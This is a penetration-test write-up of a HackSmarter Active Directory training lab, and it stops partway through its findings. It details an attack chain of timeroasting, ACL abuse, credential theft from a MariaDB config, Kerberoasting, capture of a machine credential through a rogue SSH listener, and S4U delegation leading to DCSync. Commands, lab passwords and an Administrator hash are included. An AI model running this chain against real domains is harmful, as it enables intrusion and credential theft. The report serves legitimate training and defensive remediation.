# HSM Defense — OSCP-Style Penetration Test Report

**Lab:** HackSmarter — HSM Defense  
**Target:** `10.1.152.151` — `DC.hsm-defense.local` (`hsm-defense.local`)  
**Engagement date:** 21 December 2026  
**Tester:** `matt`  
**Attack host:** `10.200.148.70` (`tun0`)  
**Starting access:** Assumed breach — `kelly.johnson:Lordofwar` (provided in `creds.txt`)  
**Outcome:** Full Active Directory compromise — user and root flags captured

| Flag | Location | Value |
|---|---|---|
| User flag | `C:\Users\caleb.turner\Desktop\user.txt` | `FLAG{HSM_OPSEC_KEEP_IT_INTERNAL}` |
| Root flag | `C:\Users\Administrator\Desktop\root.txt` | `FLAG[HSM_DELEGATION_OVERRIDE]` |

> This report contains credentials and password hashes from an isolated training lab. They are not production secrets.

---

## 1. Executive Summary

HSM Defense is a single-domain Active Directory lab consisting of one Windows Server 2019 Domain Controller, `10.1.152.151` (`DC.hsm-defense.local`). Starting from the assumed-breach account `kelly.johnson:Lordofwar`, the domain was fully compromised through a chain of identity, ACL, credential-storage, and delegation weaknesses. No memory-corruption exploit was required; every step abused legitimate Active Directory functionality or an insecure internal application.

The most consequential weaknesses were:

- A machine account (`HELPDESK01$`) with a manually set, crackable password (`Password123`), exposed through timeroasting.
- Over-permissive ACLs across machine accounts, service accounts, users, and Organizational Units, including `WriteOwner`, `WriteDacl`, `GenericAll`, `GenericWrite`, `ForceChangePassword`, and attribute-level write access to `logonHours`, `userAccountControl`, SPNs, and `msDS-AllowedToDelegateTo`.
- Plaintext MariaDB root credentials in `my.ini` on the Domain Controller and MD5 password hashes that cracked to a password reused by a privileged user (`caleb.turner`).
- An internal SSH Remote Tool (`HSM_Terminal.exe`) that accepted arbitrary target hosts and ports and transmitted the `ITOPS01$` machine credential to an attacker-controlled SSH listener.
- A final ACL-to-constrained-delegation chain: `ITOPS01$` had `WriteDacl` on `SVC_DELEGATE`; `SVC_DELEGATE` had `GenericWrite` on `HELPDESK01$`; configuring `HELPDESK01$` for constrained delegation to `ldap/DC.hsm-defense.local` allowed S4U2Self/S4U2Proxy impersonation of `Administrator` and DCSync of the Administrator NTLM hash.
- Weak domain password policy (complexity disabled, minimum length 8) and repeated use of weak passwords such as `Password123`, `//newpassword123`, `napalmcrack`, and `paSSword2459`.

**Attack path in one line:**

`kelly.johnson` → support portal tickets → timeroast `HELPDESK01$` → `SERVICEDESK` takeover → `luke.harrison` → fix `jason.caldwell` logonHours → MariaDB config + MD5 crack → spray → `caleb.turner` (**user flag**) → move `oscar.mazerath` to `IT-Tier3` and reset → `IT-SUPPORT` → targeted Kerberoast `ryan.cole` → RDP → capture `ITOPS01$` via `HSM_Terminal.exe` → `WriteDacl` `SVC_DELEGATE` → `GenericWrite` `HELPDESK01$` → constrained delegation to LDAP → S4U as `Administrator` → DCSync → Domain Administrator (**root flag**).

Both flags were read directly from the target through authenticated WinRM sessions: first as `hsmdefense\caleb.turner`, then as `hsmdefense\administrator`.

---

## 2. Scope, Rules of Engagement, and Constraints

### 2.1 Scope

- **In-scope asset:** `10.1.152.151` only (`DC.hsm-defense.local`, domain `hsm-defense.local`).
- **Engagement type:** Assumed breach. Valid domain credentials for `kelly.johnson` were supplied as the starting point.
- **Objective:** Obtain the user and root flags and document a reproducible privilege-escalation path.
- **Out of scope:** All other hosts and networks. No phishing, social engineering against real users, or denial-of-service testing was performed.

### 2.2 Constraints and environmental notes

- The Domain Controller had SMB NTLM disabled. SMB and WinRM authentication therefore used Kerberos; tooling was adapted with a dedicated `krb5.conf` and ccache files.
- The local attack host did not provide root access and `/etc/hosts` was not writable. A private mount namespace script, `hsm-run.sh`, bind-mounted a lab-specific hosts file over `/etc/hosts` for each command that required name resolution.
- Screenshot evidence was removed at the end of the engagement per the lab instructions. This report is intentionally text-only and cites retained terminal output, logs, and captures in the `~/hacksmarter/hsm_defense` directory.
- Target changes required to demonstrate impact were not reverted; they are listed in Appendix C. This was a disposable lab. In a production engagement, every change would require a documented rollback plan.

### 2.3 Target summary

- Windows Server 2019 Domain Controller hosting AD DS, DNS, LDAP, Kerberos, Global Catalog, SMB, RDP, WinRM, IIS, and hMailServer.
- Hostname: `DC`; FQDN: `DC.hsm-defense.local`; domain: `hsm-defense.local`.
- Starting credentials: `kelly.johnson:Lordofwar`.

---

## 3. Enumeration

### 3.1 Network services

A targeted TCP scan of the common Active Directory and application ports identified the following services:

| Port | Service | Observation |
|---:|---|---|
| 25/tcp | SMTP | hMailServer SMTP (`220 DC ESMTP`) |
| 53/tcp | DNS | Simple DNS Plus |
| 80/tcp | HTTP | Microsoft IIS 10.0 — title `Office Careers \| HSM Defense` |
| 88/tcp | Kerberos | Domain authentication |
| 110/tcp | POP3 | hMailServer POP3 |
| 135/tcp | MSRPC | Windows RPC |
| 139/tcp | NetBIOS-SSN | Windows netbios-ssn |
| 143/tcp | IMAP | hMailServer IMAP |
| 389/tcp | LDAP | AD DS LDAP |
| 445/tcp | SMB | Signing enabled, SMBv1 disabled, NTLM disabled |
| 464/tcp | kpasswd | Kerberos password change |
| 587/tcp | SMTP submission | hMailServer |
| 593/tcp | RPC over HTTP | Endpoint mapper |
| 636/tcp | LDAPS | AD DS over TLS |
| 3268/tcp | Global Catalog LDAP | AD DS |
| 3269/tcp | Global Catalog LDAPS | AD DS |
| 3389/tcp | RDP | Microsoft Terminal Services |
| 5985/tcp | WinRM | PowerShell Remoting |
| 9389/tcp | ADWS | Active Directory Web Services |
| 47001/tcp | WinRM | HTTP listener |

`3306/tcp` was closed externally, but later discovery showed MariaDB 10.6.16 listening on `127.0.0.1:3306`. `5986/tcp` (WinRM over TLS) was closed.

Relevant evidence: `nmap_targeted_ports.txt`, `nmap_services.txt`.

### 3.2 Web applications and support portal

- The IIS site on port 80 identified itself as **Office Careers | HSM Defense**.
- Virtual-host and content enumeration identified `support.hsm-defense.local`, an IT support portal protected by HTTP Basic authentication.
- The portal accepted `kelly.johnson:Lordofwar`.
- The authenticated dashboard exposed a ticket list and a JavaScript “engineering console.” The console itself was cosmetic: commands such as `whoami`, `hostname`, `domain`, `servers`, `tickets`, and `resolve-ticket` returned static or client-side data. However, the `db-info` command disclosed:
  - `DB Server: MariaDB 10.6.16 | Host: localhost | Port: 3306 | Status: running`

Four tickets directly shaped the attack path:

| Ticket | Creator | Key content | Relevance |
|---|---|---|---|
| `TICKET-2417` | `oscar.mazerath` | `HELPDESK01$` machine account password was changed from automatic management to a manually set password. | Hinted at a static machine-account password suitable for timeroasting. |
| `TICKET-2422` | `jason.caldwell` | Login failure `KDC_ERR_CLIENT_REVOKED`; suspected `logonHours` misconfiguration; note said to contact `luke.harrison`. | Identified `jason.caldwell` as a usable account and `luke.harrison` as the person able to correct `logonHours`. |
| `TICKET-2424` | `caleb.turner` | Reported that `GenericAll` over certain OUs did not permit user creation because of a suspected explicit Deny ACE on `CreateChild`. | Confirmed that `caleb.turner` had broad OU rights and that creating a new object was not the only option. |
| `TICKET-2440` | `ryan.cole` | The internal SSH Remote Tool used weak or no encryption and transmitted credentials; it was restricted to internal use. | Identified `HSM_Terminal.exe` as a likely credential-disclosure vector. |

Relevant evidence: `support_tickets.txt`, `support_dashboard_kelly.html`.

### 3.3 Active Directory enumeration

BloodHound collection produced the following scope:

- 28 users
- 59 groups
- 3 computer accounts: `DC$` (RID 1000), `HELPDESK01$` (RID 1105), and `ITOPS01$` (RID 1122)
- `kelly.johnson` was a member of `IT-TICKET-HANDLERS` and had no outbound ACLs visible in BloodHound.
- `caleb.turner` was a member of `Remote Management Users` and `IT OU Operators`.
- `oscar.mazerath` was a member of `IT-SUPPORT`.

The domain password policy showed `Password Complexity Flags: 000000`, a minimum password length of 8, and no maximum password age. This matched the weak passwords later recovered.

SMB enumeration with Kerberos confirmed the domain password policy and the host identity. The BloodHound data was valuable for building the initial map, but it did not show every relevant right — notably `luke.harrison`'s attribute-level write over `jason.caldwell`, which was discovered through direct ACL enumeration.

Relevant evidence: `bloodhound/`, `bh_groups.txt`, `bh_users_summary.txt`, `bh_aces_kelly.txt`, `nxc_smb_kelly_krb.txt`.

---

## 4. Initial Access — Assumed Breach

The engagement began with valid credentials for `kelly.johnson`. Because NTLM was disabled, the first step was to request a Kerberos TGT and use the resulting ccache for SMB and web authentication.

- Requested a TGT for `kelly.johnson`; saved `kelly.johnson.ccache` (`gettgt_kelly.txt`).
- Enumerated SMB shares with Kerberos: `IPC$`, `NETLOGON`, and `SYSVOL` were readable; no direct code execution or writable share was identified.
- Authenticated to `support.hsm-defense.local` with HTTP Basic credentials and extracted the ticket dataset and console JavaScript.

`kelly.johnson` provided intelligence rather than a direct path to the flags. The support portal supplied the hypotheses for the first several escalation steps, while BloodHound confirmed that `kelly.johnson` had no direct outbound ACL path.

---

## 5. Privilege Escalation Path

### 5.1 Timeroasting the static `HELPDESK01$` machine account

`TICKET-2417` stated that `HELPDESK01$` had been configured with a manually set password. Windows machine accounts can be attacked through **timeroasting**: an authenticated domain user sends MS-SNTP requests for machine-account RIDs, and the Domain Controller returns a hash derived from the machine account password. The hash can then be cracked offline.

Timeroasting across RIDs 1000–1200 returned hashes for:

- RID 1000 — `DC$`
- RID 1105 — `HELPDESK01$`
- RID 1122 — `ITOPS01$`

Only `HELPDESK01$` was cracked at this stage. Cracking with Hashcat mode `31300` and `rockyou.txt` produced:

```text
$sntp-ms$b9439908573887e078ee3f5472afd810...:Password123
```

The recovered password was `Password123`. A TGT was requested for `HELPDESK01$` and saved as `HELPDESK01$.ccache` (`gettgt_helpdesk01.txt`).

**Result:** Valid Kerberos identity as the `HELPDESK01$` machine account.

**Evidence:** `timeroast.hashes`, `timeroast.potfile`, `gettgt_helpdesk01.txt`.

---

### 5.2 `HELPDESK01$` → `SERVICEDESK` → `luke.harrison`

Direct ACL enumeration as `HELPDESK01$` showed that the machine account had `WriteOwner` over the `SERVICEDESK` group. Ownership allowed full control of the group's object, including modification of its DACL and membership.

The operations performed were:

1. Set the owner of `SERVICEDESK` to `HELPDESK01$`.
2. Granted `HELPDESK01$` `GenericAll` on `SERVICEDESK`.
3. Added `HELPDESK01$` to the `SERVICEDESK` group.
4. Re-requested a TGT for `HELPDESK01$` so the new group membership was reflected in the ticket.

Captured output:

```text
[+] Old owner S-1-5-21-1508256018-1502282808-1859300581-512 is now replaced by HELPDESK01$ on SERVICEDESK
[+] HELPDESK01$ has now GenericAll on SERVICEDESK
[+] HELPDESK01$ added to SERVICEDESK
[*] Saving ticket in HELPDESK01$.ccache
```

`SERVICEDESK` held `ForceChangePassword` over `jason.caldwell`, `ethan.mercer`, and `luke.harrison`. Using the inherited rights, the password of `luke.harrison` was reset to `Password123`, and a TGT was obtained (`LUKE.HARRISON.ccache`). The same `ForceChangePassword` right over `jason.caldwell` was available and was used after correcting his `logonHours` restriction (Section 5.3).

**Result:** Valid Kerberos identity as `luke.harrison`, a member of the path to `jason.caldwell`.

**Evidence:** `helpdesk01_abuse.log`, `gettgt_helpdesk01.txt`, `tickets/`.

---

### 5.3 Fixing `jason.caldwell` `logonHours` and obtaining WinRM access

`TICKET-2422` reported that `jason.caldwell` received `KDC_ERR_CLIENT_REVOKED` and that `luke.harrison` should be contacted about `logonHours`. Direct attribute-level ACL enumeration as `luke.harrison` confirmed write access to `CN=jason.caldwell,CN=Users,DC=hsm-defense,DC=local`, including:

```text
logonHours: WRITE
```

The account's `logonHours` had been set to disallow all logons. To restore normal logon hours, the attribute was written as 21 bytes of `0xFF`, represented in base64 as 28 `/` characters:

```bash
bloodyAD --host dc.hsm-defense.local -d hsm-defense.local ... \
  set object jason.caldwell logonHours --raw --b64 -v '////////////////////////////'
```

Readback showed:

```text
logonHours: ////////////////////////////
```

The password was reset to `Password123` using the `SERVICEDESK` `ForceChangePassword` right, a TGT was requested, and Kerberos authentication to WinRM succeeded. Evil-WinRM confirmed the identity as `hsmdefense\jason.caldwell` on host `DC`.

**Analysis:** `KDC_ERR_CLIENT_REVOKED` is frequently associated with disabled or revoked accounts, but here the ticket correctly pointed to `logonHours`. The ability of a standard user (`luke.harrison`) to modify `logonHours` on another user's account — combined with `SERVICEDESK`'s password-reset rights — allowed the account to be reactivated and taken over.

**Result:** Interactive WinRM shell as `jason.caldwell` on the Domain Controller.

**Evidence:** `luke_writable.txt`, `helpdesk01_abuse.log`, `jason_enum.txt`, `evilwinrm_jason_test.txt`.

---

### 5.4 MariaDB configuration disclosure, MD5 cracking, and password spray → `caleb.turner` (User Flag)

Inside the `jason.caldwell` WinRM session, the MariaDB configuration file at `C:\Program Files\MariaDB 10.6\data\my.ini` was readable. It contained:

```ini
database_user=root
database_password=pa$$w0rd12
```

Using the bundled `mysql.exe` client against `127.0.0.1:3306`, the `new_employees` database was enumerated. The `employees` table contained three rows with MD5 password hashes:

| id | username | MD5 hash |
|---:|---|---|
| 1 | `aaron.pierce` | `d482a055616317f569cd1ab90325479e` |
| 2 | `nathan.reed` | `d482a055616317f569cd1ab90325479e` |
| 4 | `adam.brooks` | `f3a4f28a0aaf388c0ce16a6011acf511` |

The hash `d482a055616317f569cd1ab90325479e` cracked to exactly:

```text
//newpassword123
```

The two leading forward slashes were significant. Attempts to spray `newpassword123` and `/newpassword123` failed with `KDC_ERR_PREAUTH_FAILED`; the exact value `//newpassword123` succeeded. Verification with MD5 confirmed the value.

A Kerberos SMB password spray against domain users produced two valid hits:

```text
[+] hsm-defense.local\aaron.pierce://newpassword123
[+] hsm-defense.local\caleb.turner://newpassword123
```

`caleb.turner` was a member of `Remote Management Users` and `IT OU Operators`. A Kerberos TGT was requested and WinRM was accessed as `caleb.turner`. The shell confirmed:

```text
whoami
hsmdefense\caleb.turner
```

The user flag was read from `C:\Users\caleb.turner\Desktop\user.txt`:

```text
FLAG{HSM_OPSEC_KEEP_IT_INTERNAL}
```

**Result:** User flag captured; access as `caleb.turner`, with WinRM and OU-level rights.

**Evidence:** `mariadb_enum.txt`, `employee_hashes.txt`, `employee_md5.potfile`, `spray_default_password.txt`, `caleb_session.txt`, `gettgt_caleb.txt`, `user_flag.txt`.

---

### 5.5 Cross-OU ACL abuse: `oscar.mazerath` → `IT-SUPPORT`

Enumeration as `caleb.turner` showed write access to `CN=oscar.mazerath,OU=IT-Tier1,DC=hsm-defense,DC=local`. `caleb.turner`'s `IT OU Operators` group also had broad effective rights over `OU=IT-Tier3`, including `CREATE_CHILD`, `WRITE`, `OWNER: WRITE`, and `DACL: WRITE`.

`TICKET-2424` had reported that an explicit Deny ACE on `CreateChild` blocked creation of new user objects in certain OUs. Creating a new object was unnecessary: moving an existing object into the tier where `caleb.turner` had rights was sufficient.

The distinguished name of `oscar.mazerath` was changed:

```text
CN=OSCAR.MAZERATH,OU=IT-Tier1,DC=hsm-defense,DC=local
        ↓
CN=OSCAR.MAZERATH,OU=IT-Tier3,DC=hsm-defense,DC=local
```

Captured output:

```text
[+] OSCAR.MAZERATH's distinguishedName has been updated

distinguishedName: CN=OSCAR.MAZERATH,OU=IT-Tier3,DC=hsm-defense,DC=local
[+] Password changed successfully!
[*] Saving ticket in oscar.mazerath.ccache
```

After the move, `caleb.turner` inherited authority over Oscar through the `IT-Tier3` permissions, reset Oscar's password to `Password123`, and requested a TGT. Oscar was a member of `IT-SUPPORT`, which held `GenericWrite` over `ryan.cole`, `dylan.foster`, and `evan.carter`.

**Result:** Valid Kerberos identity as `oscar.mazerath` (`IT-SUPPORT`), giving write access to peer accounts including `ryan.cole`.

**Evidence:** `caleb_writable.txt`, `caleb_oscar_move.log`, `oscar_writable.txt`, `tickets/oscar.mazerath.ccache`.

---

### 5.6 Targeted Kerberoasting of `ryan.cole`

Using `IT-SUPPORT`'s `GenericWrite` over `ryan.cole`, two attributes were modified:

1. `msDS-SupportedEncryptionTypes` was set to `4` (RC4-HMAC), removing stronger encryption types from the account.
2. A service principal name was added: `HTTP/planted-svc.hsm-defense.local`.

A Kerberos service ticket was then requested for `RYAN.COLE` with Impacket's `GetUserSPNs.py` in Kerberos mode:

```bash
GetUserSPNs.py -k -no-pass -dc-ip 10.1.152.151 -request-user RYAN.COLE ...
```

The resulting `$krb5tgs$23$...` ticket was cracked with Hashcat mode `13100` and `rockyou.txt`:

```text
napalmcrack
```

`ryan.cole` was a member of `Remote Desktop Users`. A TGT was obtained (`ryan.cole.ccache`) and a FreeRDP session was launched with Kerberos and a redirected drive for evidence collection. The desktop contained:

```text
HSM-Defense IT_Notice_SSH-Remote-Tool_Usage.eml
HSM_Terminal.exe   (24,862,848 bytes)
```

**Result:** RDP access as `ryan.cole` and access to the internal SSH Remote Tool.

**Evidence:** `ryan_kerberoast.log`, `ryanspn.txt`, `ryanspn.potfile`, `hashcat_ryan.log`, `ryan_password.txt`, `gettgt_ryan.txt`, `rdp_share/`.

---

### 5.7 `HSM_Terminal.exe` credential capture → `ITOPS01$`

The desktop email notice stated that the SSH Remote Tool was intended for internal use only because legacy factory terminals did not support modern encryption and connections could use “very limited or almost no encryption.” This warning made the tool a high-value target.

Static analysis showed that `HSM_Terminal.exe` was a PyInstaller one-file application using Python 3.11. The embedded `ssh_remote2.pyc` was protected with PyArmor, so its source was not directly recoverable. Dynamic analysis was used instead.

The GUI exposed editable `TARGET_HOST` and `PORT` fields with `SCAN TARGET` and `ESTABLISH CONNECTION` buttons. There was no visible host allowlist or host-key verification.

A minimal Paramiko SSH listener (`ssh_capture.py`) was started on the attacker host at `10.200.148.70:2222` to log authentication attempts. Reachability from the Domain Controller was confirmed with `Test-NetConnection`, which returned `True` for TCP port 2222.

In the RDP session, `HSM_Terminal.exe` was pointed at `10.200.148.70:2222` and `ESTABLISH CONNECTION` was clicked. The capture log recorded:

```text
[2026-12-21T09:08:58] [CONNECT] peer=10.1.152.151:50130 local_port=2222
[2026-12-21T09:08:59] [PASSWORD] peer=10.1.152.151:50130 local_port=2222 username='ITOPS01$' password='paSSword2459'
```

The tool sent the `ITOPS01$` machine account credential to an arbitrary host and port. The password was transmitted as an SSH password to a server the client had never previously trusted, demonstrating that no effective host-key verification or endpoint allowlist prevented credential disclosure. The email's “internal use only” restriction was not an enforceable security boundary.

**Result:** Credential `ITOPS01$:paSSword2459` captured.

**Evidence:** `ssh_capture.py`, `ssh_capture.log`, `ssh_capture_stdout.log`, `credentials_captured.txt`, `rdp_share/HSM_Terminal.exe`, `rdp_share/HSM-Defense IT_Notice_SSH-Remote-Tool_Usage.eml`.

---

### 5.8 `ITOPS01$` → `SVC_DELEGATE` → `HELPDESK01$` constrained delegation

A TGT was requested for `ITOPS01$` using the captured password (`gettgt_itops01.txt`). Enumeration as `ITOPS01$` showed `DACL: WRITE` (`WriteDacl`) on the `Service Delegation Account` (`SVC_DELEGATE`):

```text
distinguishedName: CN=Service Delegation Account,CN=Users,DC=hsm-defense,DC=local
DACL: WRITE
```

`ITOPS01$` granted itself `GenericAll` on `SVC_DELEGATE`, then reset the account's password to `Password123` and requested a TGT (`svc_delegate.ccache`).

As `svc_delegate`, enumeration showed `GenericWrite` over `HELPDESK01$`. Before modification, `HELPDESK01$` had:

```text
distinguishedName: CN=HELPDESK01,CN=Computers,DC=hsm-defense,DC=local
servicePrincipalName: http/HELPDESK01.hsm-defense.local
userAccountControl: WORKSTATION_TRUST_ACCOUNT; DONT_EXPIRE_PASSWORD
```

Because `HELPDESK01$` already had an SPN, it could issue an S4U2Self service ticket. `SVC_DELEGATE` added the `TRUSTED_TO_AUTH_FOR_DELEGATION` flag to `HELPDESK01$`'s `userAccountControl` and set `msDS-AllowedToDelegateTo` to `ldap/DC.hsm-defense.local`:

```text
[+] ['TRUSTED_TO_AUTH_FOR_DELEGATION'] property flags added to HELPDESK01$'s userAccountControl
[+] HELPDESK01$'s msDS-AllowedToDelegateTo has been updated

distinguishedName: CN=HELPDESK01,CN=Computers,DC=hsm-defense,DC=local
msDS-AllowedToDelegateTo: ldap/DC.hsm-defense.local
servicePrincipalName: http/HELPDESK01.hsm-defense.local
userAccountControl: WORKSTATION_TRUST_ACCOUNT; DONT_EXPIRE_PASSWORD; TRUSTED_TO_AUTH_FOR_DELEGATION
```

This configuration turns `HELPDESK01$` into a delegation bridge: an attacker controlling it can request a service ticket for `ldap/DC.hsm-defense.local` on behalf of any user, including `Administrator`.

**Result:** `HELPDESK01$` configured for constrained delegation to the Domain Controller's LDAP service.

**Evidence:** `itops01_writable.txt`, `itops01_abuse.log`, `gettgt_itops01.txt`, `helpdesk01_before_delegation.txt`, `delegation_setup.log`.

---

### 5.9 S4U impersonation, DCSync, and Domain Administrator (Root Flag)

Impacket's `getST.py` was used with the `svc_delegate` ccache to request an S4U2Self ticket for `HELPDESK01$`, followed by an S4U2Proxy ticket for `ldap/DC.hsm-defense.local` while impersonating `Administrator`:

```bash
getST.py -k -no-pass -dc-ip 10.1.152.151 \
  -spn ldap/DC.hsm-defense.local -impersonate Administrator ...
```

Output:

```text
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@ldap_DC.hsm-defense.local@HSM-DEFENSE.LOCAL.ccache
```

Using the delegated Kerberos credential, Impacket `secretsdump.py` was run with DCSync options (`-k -no-pass -just-dc-user Administrator`). It extracted the Administrator NTLM hash:

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:639428eb318f47dae9703363da3fb30f:::
```

The NTLM hash `639428eb318f47dae9703363da3fb30f` was then used for pass-the-hash to request a TGT for `Administrator` (`Administrator.ccache`, `gettgt_admin.txt`). Evil-WinRM authenticated with Kerberos against the Domain Controller and confirmed:

```text
whoami
hsmdefense\administrator
hostname
DC
```

The root flag was read from `C:\Users\Administrator\Desktop\root.txt`:

```text
FLAG[HSM_DELEGATION_OVERRIDE]
```

**Result:** Domain Administrator compromise and root flag capture. The domain is fully compromised; a DCSync of `krbtgt` would permit unrestricted persistence if this were a production engagement.

**Evidence:** `getst_admin.log`, `dcsync_admin.log`, `gettgt_admin.txt`, `admin_root.txt`, `root_flag.txt`, `tickets/`.

---

## 6. Findings

| ID | Severity | Finding | Primary asset |
|---|---|---|---|
| F-01 | Critical | Insecure SSH Remote Tool transmits `ITOPS01$` credentials to an arbitrary host | `HSM_Terminal.exe`, `ITOPS01$` |
| F-02 | Critical | ACL chain enables constrained-delegation abuse, S4U impersonation, and DCSync | `SVC_DELEGATE`, `HELPDESK01$`, `DC` |
| F-03 | High | Static machine account password (`HELPDESK01$`) crackable via timeroasting; `WriteOwner` on `SERVICEDESK` | `HELPDESK01$`, `SERVICEDESK` |
| F-04 | High | Privileged users can modify another user's `logonHours` and reset passwords to reactivate accounts | `luke.harrison`, `jason.caldwell` |
| F-05 | High | Plaintext MariaDB root credentials, MD5 password hashes, and password reuse → `caleb.turner` | MariaDB on `DC`, `caleb.turner` |
| F-06 | High | Cross-OU ACL abuse and object move place `oscar.mazerath` under attacker-controlled permissions | `caleb.turner`, `oscar.mazerath`, `IT-Tier3` |
| F-07 | High | Targeted Kerberoasting via `GenericWrite` over `ryan.cole` (SPN injection and RC4 downgrade) | `oscar.mazerath`, `IT-SUPPORT`, `ryan.cole` |
| F-08 | High | Weak domain password policy and password reuse across multiple account types | `hsm-defense.local` |
| F-09 | Medium | Support portal exposes security-sensitive operational details to ticket handlers | `support.hsm-defense.local` |

### F-01 — Critical — Insecure SSH Remote Tool leaks domain machine credentials

**Affected:** `HSM_Terminal.exe`; `ITOPS01$` machine account.

**Description:** `HSM_Terminal.exe` accepted an arbitrary `TARGET_HOST` and `PORT` and sent the `ITOPS01$` username and password to that host. It did not enforce an allowlist or validate the SSH server host key, and the companion email acknowledged the tool used weak or absent encryption for legacy terminal compatibility. An attacker who can influence network routing or trick a user into changing the target can capture the embedded credential.

**Evidence:** `ssh_capture.log` recorded `username='ITOPS01$' password='paSSword2459'` from `10.1.152.151:50130`. The desktop email and `TICKET-2440` documented the security concern.

**Impact:** Direct compromise of `ITOPS01$`, a domain machine account with `WriteDacl` over `SVC_DELEGATE`. The captured credential was the entry point to the final delegation chain and Domain Administrator compromise.

**Remediation:** Retire or rewrite the tool. Use a modern SSH implementation that validates host keys, uses certificate-based authentication, and never stores static credentials in the client. If legacy terminal access is unavoidable, isolate it on a dedicated management VLAN, require per-device credentials or a gMSA, allowlist terminal endpoints, and monitor outbound SSH. Rotate `ITOPS01$` and all credentials used by the tool.

---

### F-02 — Critical — ACL chain enables constrained delegation abuse and DCSync

**Affected:** `ITOPS01$`, `SVC_DELEGATE` (`CN=Service Delegation Account`), `HELPDESK01$`, `DC.hsm-defense.local`.

**Description:** `ITOPS01$` had `WriteDacl` over `SVC_DELEGATE`. `SVC_DELEGATE` had `GenericWrite` over `HELPDESK01$`. Those two rights allowed the tester to grant `GenericAll`, reset `SVC_DELEGATE`'s password, add `TRUSTED_TO_AUTH_FOR_DELEGATION` to `HELPDESK01$`, and set `msDS-AllowedToDelegateTo` to `ldap/DC.hsm-defense.local`. The resulting constrained-delegation configuration was used for S4U2Self/S4U2Proxy impersonation of `Administrator` and DCSync.

**Evidence:** `itops01_writable.txt`, `itops01_abuse.log`, `delegation_setup.log`, `getst_admin.log`, `dcsync_admin.log`.

**Impact:** Domain Administrator compromise. An attacker with access to either `ITOPS01$` or `SVC_DELEGATE` could reproduce the chain at will.

**Remediation:** Remove `WriteDacl` from `ITOPS01$` over `SVC_DELEGATE` and remove `GenericWrite` from `SVC_DELEGATE` over `HELPDESK01$`. Audit and reduce ACLs on all service and machine accounts. Restrict who can modify `msDS-AllowedToDelegateTo`, `userAccountControl`, and SPNs. Mark privileged accounts as “sensitive and cannot be delegated” and add Tier-0 administrators to `Protected Users`. Remove unnecessary constrained delegation; if delegation is required, scope it to specific services and monitor service-ticket requests for high-value SPNs such as `ldap/DC`.

---

### F-03 — High — Static `HELPDESK01$` password and `WriteOwner` over `SERVICEDESK`

**Affected:** `HELPDESK01$`, `SERVICEDESK`.

**Description:** `TICKET-2417` disclosed that `HELPDESK01$` used a manually set password instead of automatic machine-account rotation. Timeroasting returned the account's MS-SNTP hash, which cracked to `Password123`. In addition, `HELPDESK01$` had `WriteOwner` over the `SERVICEDESK` group. Taking ownership, granting `GenericAll`, and adding the machine account to the group allowed password resets for `luke.harrison`, `jason.caldwell`, and `ethan.mercer`.

**Evidence:** `timeroast.hashes`, `timeroast.potfile`, `gettgt_helpdesk01.txt`, `helpdesk01_abuse.log`.

**Impact:** Machine-account takeover, full control of the `SERVICEDESK` group, and password-reset authority over three user accounts, including the path to `jason.caldwell`.

**Remediation:** Reset `HELPDESK01$`'s password and restore automatic machine-account password rotation. Prefer gMSA or dMSA where possible. Remove `WriteOwner` from `HELPDESK01$` over `SERVICEDESK`; audit ownership of security groups. Reduce MS-SNTP exposure by restricting UDP 123 to Domain Controllers and monitoring unusual timeroasting queries. Enforce strong machine-account passwords and alert on offline-cracking patterns when machine hashes are suspected to be exposed.

---

### F-04 — High — Attribute-level write over `logonHours` enables account reactivation

**Affected:** `luke.harrison` (writer), `jason.caldwell` (target), `SERVICEDESK` group.

**Description:** `jason.caldwell` was unable to log in because `logonHours` was set to disallow all hours. `luke.harrison` had `WRITE` over `jason.caldwell`'s directory object, including the `logonHours` attribute. The tester set `logonHours` to 21 bytes of `0xFF`, reset the password through `SERVICEDESK`'s `ForceChangePassword` right, and authenticated over WinRM.

**Evidence:** `luke_writable.txt` showed `logonHours: WRITE`; `helpdesk01_abuse.log` showed the password resets; `jason_enum.txt` and `evilwinrm_jason_test.txt` confirm the result.

**Impact:** Reactivation of a restricted account and access to the Domain Controller's local MariaDB configuration. The MariaDB credentials led directly to `caleb.turner` and the user flag.

**Remediation:** Remove write access to `logonHours` and other logon-control attributes from standard users. Restrict help-desk password resets to workflow-driven, audited tooling. Do not use `logonHours` as the sole control for disabled or restricted accounts; use account-disable flags with formal approval. Monitor directory attribute changes to security-relevant fields.

---

### F-05 — High — Plaintext MariaDB credentials, unsalted MD5 hashes, and password reuse

**Affected:** MariaDB 10.6.16 on `DC.hsm-defense.local`; `caleb.turner`; `aaron.pierce`; `adam.brooks`; `nathan.reed`.

**Description:** `C:\Program Files\MariaDB 10.6\data\my.ini` contained the `root` database password in plaintext. The `new_employees.employees` table stored MD5 password hashes. The shared hash for `aaron.pierce` and `nathan.reed` cracked to `//newpassword123`, and that exact password was reused by `caleb.turner` (and `aaron.pierce`). `caleb.turner` was in `Remote Management Users` and `IT OU Operators`. The tester authenticated to WinRM and read the user flag.

**Evidence:** `mariadb_enum.txt`, `employee_hashes.txt`, `employee_md5.potfile`, `spray_default_password.txt`, `caleb_session.txt`.

**Impact:** Compromise of a privileged user with WinRM access and OU-level rights; user flag capture and further escalation into `IT-Tier3`.

**Remediation:** Do not store database credentials in plaintext configuration files readable by service accounts or administrators. Use a secrets manager or Windows integrated authentication with restrictive ACLs. Replace MD5 with a salted, memory-hard password hash (bcrypt, scrypt, or Argon2id). Rotate the MariaDB root password. Enforce unique passwords per user and monitor for credential reuse. Restrict WinRM access to privileged management hosts and require MFA.

---

### F-06 — High — Cross-OU ACL abuse and object move into an attacker-controlled tier

**Affected:** `caleb.turner`, `IT OU Operators`, `oscar.mazerath`, `IT-Tier1`, `IT-Tier3`.

**Description:** `caleb.turner` had write access to `oscar.mazerath` in `OU=IT-Tier1`. `IT OU Operators` held broad rights on `OU=IT-Tier3` (including `CREATE_CHILD`, `WRITE`, `OWNER: WRITE`, and `DACL: WRITE`). `TICKET-2424` noted a Deny ACE on `CreateChild` that blocked new user creation in some OUs, but moving an existing user object into `IT-Tier3` succeeded. Once `oscar.mazerath` was moved, `caleb.turner` could reset its password and obtain a TGT. Oscar's `IT-SUPPORT` membership provided `GenericWrite` over `ryan.cole`, `dylan.foster`, and `evan.carter`.

**Evidence:** `caleb_writable.txt`, `caleb_oscar_move.log`, `oscar_writable.txt`, `tickets/oscar.mazerath.ccache`.

